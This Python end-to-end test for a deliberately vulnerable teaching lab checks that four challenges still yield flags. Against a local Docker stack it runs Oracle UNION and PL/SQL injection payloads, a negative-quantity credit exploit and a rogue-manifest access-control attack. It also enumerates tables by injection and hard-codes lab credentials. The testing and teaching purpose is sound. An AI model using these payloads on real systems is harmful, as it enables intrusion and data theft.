#!/usr/bin/env python3
"""
End-to-end challenge test for OracleSecLab (LAB / CI ONLY).

Drives all four intended vulnerabilities through the real HTTP endpoints of a
running stack (Docker Compose) and asserts each one still yields a well-formed
DBS401{...} flag. It never hard-codes flag values, so it keeps passing when the
flags are generated per-instance.

  Challenge 1  Oracle UNION SQL injection in search.php  -> assemble 3 fragments
  Challenge 2  negative-quantity logic flaw in store.php -> unlock flag item
  Challenge 3  broken access control + manifest poisoning -> admin update flag
  Challenge 4  PL/SQL injection via course_lookup.php    -> flag from PLSQL_VAULT

Usage (defaults target a local `docker compose up` stack):
  python tests/e2e_challenges.py
Environment overrides:
  TARGET_BASE    default http://localhost:8080/dbs401-oracle-app
  PARTNER_BASE   default http://localhost:8081
  ATTACKER_HOST  default host.docker.internal   (how the web container reaches us)
  ATTACKER_PORT  default 9000
  STUDENT_USER/STUDENT_PASS/ADMIN_USER/ADMIN_PASS
"""
from __future__ import annotations

import base64
import html
import http.server
import json
import os
import re
import sys
import threading
import time
from urllib.parse import quote

import requests

TARGET = os.environ.get("TARGET_BASE", "http://localhost:8080/dbs401-oracle-app").rstrip("/")
PARTNER = os.environ.get("PARTNER_BASE", "http://localhost:8081").rstrip("/")
ATTACKER_HOST = os.environ.get("ATTACKER_HOST", "host.docker.internal")
ATTACKER_PORT = int(os.environ.get("ATTACKER_PORT", "9000"))
STUDENT_USER = os.environ.get("STUDENT_USER", "student1")
STUDENT_PASS = os.environ.get("STUDENT_PASS", "Student@123")
ADMIN_USER = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "Admin@DBS401!2024")

FLAG_RE = re.compile(r"DBS401\{[^}]+\}")
TIMEOUT = 15


def log(msg: str) -> None:
    print(msg, flush=True)


def login(session: requests.Session, user: str, password: str) -> bool:
    r = session.post(f"{TARGET}/login.php", data={"username": user, "password": password},
                     allow_redirects=True, timeout=TIMEOUT)
    return r.status_code == 200 and "Invalid username" not in r.text


def wait_for_stack(max_seconds: int = 900) -> None:
    """Block until the DB is seeded and a normal student can log in."""
    log(f"[*] Waiting for stack at {TARGET} (up to {max_seconds}s) ...")
    deadline = time.time() + max_seconds
    while time.time() < deadline:
        try:
            s = requests.Session()
            if login(s, STUDENT_USER, STUDENT_PASS):
                log("[+] Stack is up and seeded.")
                return
        except requests.RequestException:
            pass
        time.sleep(5)
    raise SystemExit("[FATAL] Stack did not become ready in time.")


# ---- cell extraction from search.php results ---------------------------------

def union_cell(session: requests.Session, expr: str, where: str) -> str:
    """Return the value of `expr` from `where` via a UNION injection in ?q=.
    search.php selects (student_id NUMBER, full_name VARCHAR, major VARCHAR);
    we place our value in the second (VARCHAR) column."""
    payload = f"zzzno%') UNION SELECT 1, {expr}, 'x' FROM {where}--"
    r = session.get(f"{TARGET}/search.php", params={"q": payload}, timeout=TIMEOUT)
    r.raise_for_status()
    cells = re.findall(r"<td>(.*?)</td>", r.text, re.S)
    # second column of the injected row carries our value; return the longest cell
    vals = [html.unescape(c.strip()) for c in cells if c.strip()]
    if not vals:
        raise AssertionError("UNION injection returned no cells (SQLi may be broken)")
    return max(vals, key=len)


# ---- Challenge 1 -------------------------------------------------------------

def challenge1(session: requests.Session) -> str:
    log("[*] Challenge 1: Oracle UNION SQL injection ...")
    part_a_hex = union_cell(session, "flag_part", "FLAGS WHERE flag_code='FL1_PART_A'")
    meta = union_cell(session, "metadata_note", "AUDIT_LOGS WHERE action='SYSTEM_AUDIT_CHECK'")
    part_c_b64 = union_cell(session, "config_value", "CONFIG_STORE WHERE config_key='sys_alpha_marker'")

    a = bytes.fromhex(part_a_hex.strip()).decode()
    frag = json.loads(meta).get("fragment", "")
    b = frag[::-1]  # Part B is stored reversed
    c = base64.b64decode(part_c_b64.strip()).decode()
    flag = a + b + c
    log(f"    part A (hex)     -> {a}")
    log(f"    part B (reverse) -> {b}")
    log(f"    part C (base64)  -> {c}")
    assert FLAG_RE.fullmatch(flag), f"assembled flag malformed: {flag!r}"
    log(f"[+] Challenge 1 flag: {flag}")
    return flag


# ---- Challenge 2 -------------------------------------------------------------

def challenge2(session: requests.Session) -> str:
    log("[*] Challenge 2: negative-quantity credit manipulation ...")
    # item 1 costs 100 credits; a large negative quantity inverts the deduction.
    r = session.post(f"{TARGET}/store.php",
                     data={"buy": "1", "item_id": "1", "quantity": "-10000"},
                     allow_redirects=True, timeout=TIMEOUT)
    m = FLAG_RE.search(r.text)
    if not m:
        # re-fetch in case the flag renders on a subsequent load
        m = FLAG_RE.search(session.get(f"{TARGET}/store.php", timeout=TIMEOUT).text)
    assert m, "store.php did not reveal a flag after the exploit"
    log(f"[+] Challenge 2 flag: {m.group(0)}")
    return m.group(0)


# ---- Challenge 3 -------------------------------------------------------------

class _Manifest(http.server.BaseHTTPRequestHandler):
    payload = b"{}"

    def do_GET(self):  # noqa: N802
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(self.payload)))
        self.end_headers()
        self.wfile.write(self.payload)

    def log_message(self, *a):  # silence
        return


def challenge3(student: requests.Session) -> str:
    log("[*] Challenge 3: broken access control + manifest poisoning ...")
    # The genuine first-half hex is public in the baseline manifest; a solver
    # reuses it and only bumps the version. This mirrors the intended attack
    # and stays correct when the flag is generated per-instance.
    base = requests.get(f"{PARTNER}/manifest.json", timeout=TIMEOUT).json()
    flag_part = base["flag_part"]
    _Manifest.payload = json.dumps({
        "version": "9.9.9", "status": "critical", "checksum": "ci", "flag_part": flag_part,
    }).encode()

    server = http.server.ThreadingHTTPServer(("0.0.0.0", ATTACKER_PORT), _Manifest)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        rogue_url = f"http://{ATTACKER_HOST}:{ATTACKER_PORT}/manifest.json"
        r = student.post(f"{TARGET}/partner_config.php",
                         data={"manifest_url": rogue_url}, allow_redirects=True, timeout=TIMEOUT)
        assert ("updated successfully" in r.text.lower() or rogue_url in r.text), \
            "partner_config.php did not accept the poisoned URL (access control may be fixed)"

        admin = requests.Session()
        assert login(admin, ADMIN_USER, ADMIN_PASS), "admin login failed"
        r = admin.get(f"{TARGET}/admin.php", params={"check_updates": "1"}, timeout=TIMEOUT)
        m = FLAG_RE.search(r.text)
        assert m, "admin update did not reveal a flag"
        log(f"[+] Challenge 3 flag: {m.group(0)}")
        return m.group(0)
    finally:
        server.shutdown()


def challenge4(session: requests.Session) -> str:
    log("[*] Challenge 4: PL/SQL injection via EXECUTE IMMEDIATE ...")
    # The PHP binds the argument, but FN_COURSE_LOOKUP concatenates it into
    # dynamic SQL, so the injection lands inside the stored function. Filter to
    # a single row to avoid the TOO_MANY_ROWS decoy trap.
    payload = "zzz' UNION SELECT secret_flag FROM PLSQL_VAULT WHERE label='CHALLENGE_4'--"
    r = session.get(f"{TARGET}/course_lookup.php", params={"code": payload}, timeout=TIMEOUT)
    m = FLAG_RE.search(html.unescape(r.text))
    assert m, "PL/SQL injection did not reveal a flag (stored function may be fixed)"
    log(f"[+] Challenge 4 flag: {m.group(0)}")
    return m.group(0)


# ---- shortcuts ----------------------------------------------------------------

def check_no_shortcuts(session: requests.Session, flags: dict[str, str]) -> None:
    """Challenge 1 gives read access to everything the app user can see. Scan all
    of it: no complete flag may be there, or one injection solves the whole lab."""
    log("[*] Shortcuts: looking for complete flags the app user can read ...")

    def hits(table: str, column: str, needle: str) -> int:
        # search.php logs its queries, so split the needle or it finds itself.
        half = len(needle) // 2
        got = union_cell(session, "'n='||COUNT(*)",
                         f"{table} WHERE INSTR({column},'{needle[:half]}'||'{needle[half:]}')>0")
        return int(re.fullmatch(r"n=(\d+)", got)[1])

    assert hits("CONFIG_STORE", "config_key", "sys_alpha_marker") == 1, "the scan itself is broken"

    needles = {name: flag[len("DBS401{"):-1] for name, flag in flags.items()}
    # Flag 3 is stored as two hex halves; the second one is the secret half.
    needles["Challenge 3 (hex half)"] = flags["Challenge 3"][-10:].encode().hex()

    tables = union_cell(session, "LISTAGG(owner||'.'||table_name,' ')",
                        "ALL_TABLES WHERE owner LIKE 'DBS401%'").split()
    assert len(tables) > 10, f"unexpected table list: {tables}"
    for table in tables:
        owner, name = table.split(".")
        assert owner == "DBS401_USER", f"the app user can read {table}"
        columns = union_cell(session, "LISTAGG(column_name,' ')||' -'",
                             f"USER_TAB_COLUMNS WHERE table_name='{name}' AND data_type IN ('VARCHAR2','CLOB')")
        for column in columns.split()[:-1]:
            for challenge, needle in needles.items():
                assert hits(name, column, needle) == 0, f"{name}.{column} leaks the flag of {challenge}"

    # The function of Challenge 4 runs as another user, so check from there too.
    r = session.get(f"{TARGET}/course_lookup.php", timeout=TIMEOUT, params={
        "code": "zzz' UNION SELECT 'n='||COUNT(*) FROM ALL_TABLES WHERE owner='DBS401_RUNTIME'--"})
    assert "n=0" in r.text, "FN_COURSE_LOOKUP can read the generated flags"
    log(f"[+] {len(tables)} tables scanned, no complete flag found")


def main() -> int:
    wait_for_stack()
    results: dict[str, bool] = {}
    flags: dict[str, str] = {}
    student = requests.Session()
    if not login(student, STUDENT_USER, STUDENT_PASS):
        raise SystemExit("[FATAL] student login failed")

    for name, fn in (("Challenge 1", lambda: challenge1(student)),
                     ("Challenge 2", lambda: challenge2(student)),
                     ("Challenge 3", lambda: challenge3(student)),
                     ("Challenge 4", lambda: challenge4(student)),
                     ("No shortcuts", lambda: check_no_shortcuts(student, flags))):
        try:
            flags[name] = fn()
            results[name] = True
        except Exception as e:  # noqa: BLE001
            results[name] = False
            log(f"[FAIL] {name}: {e}")

    log("\n==================== E2E RESULTS ====================")
    for name, ok in results.items():
        log(f"  {name}: {'PASS' if ok else 'FAIL'}")
    log("====================================================")
    return 0 if all(results.values()) else 1


if __name__ == "__main__":
    sys.exit(main())
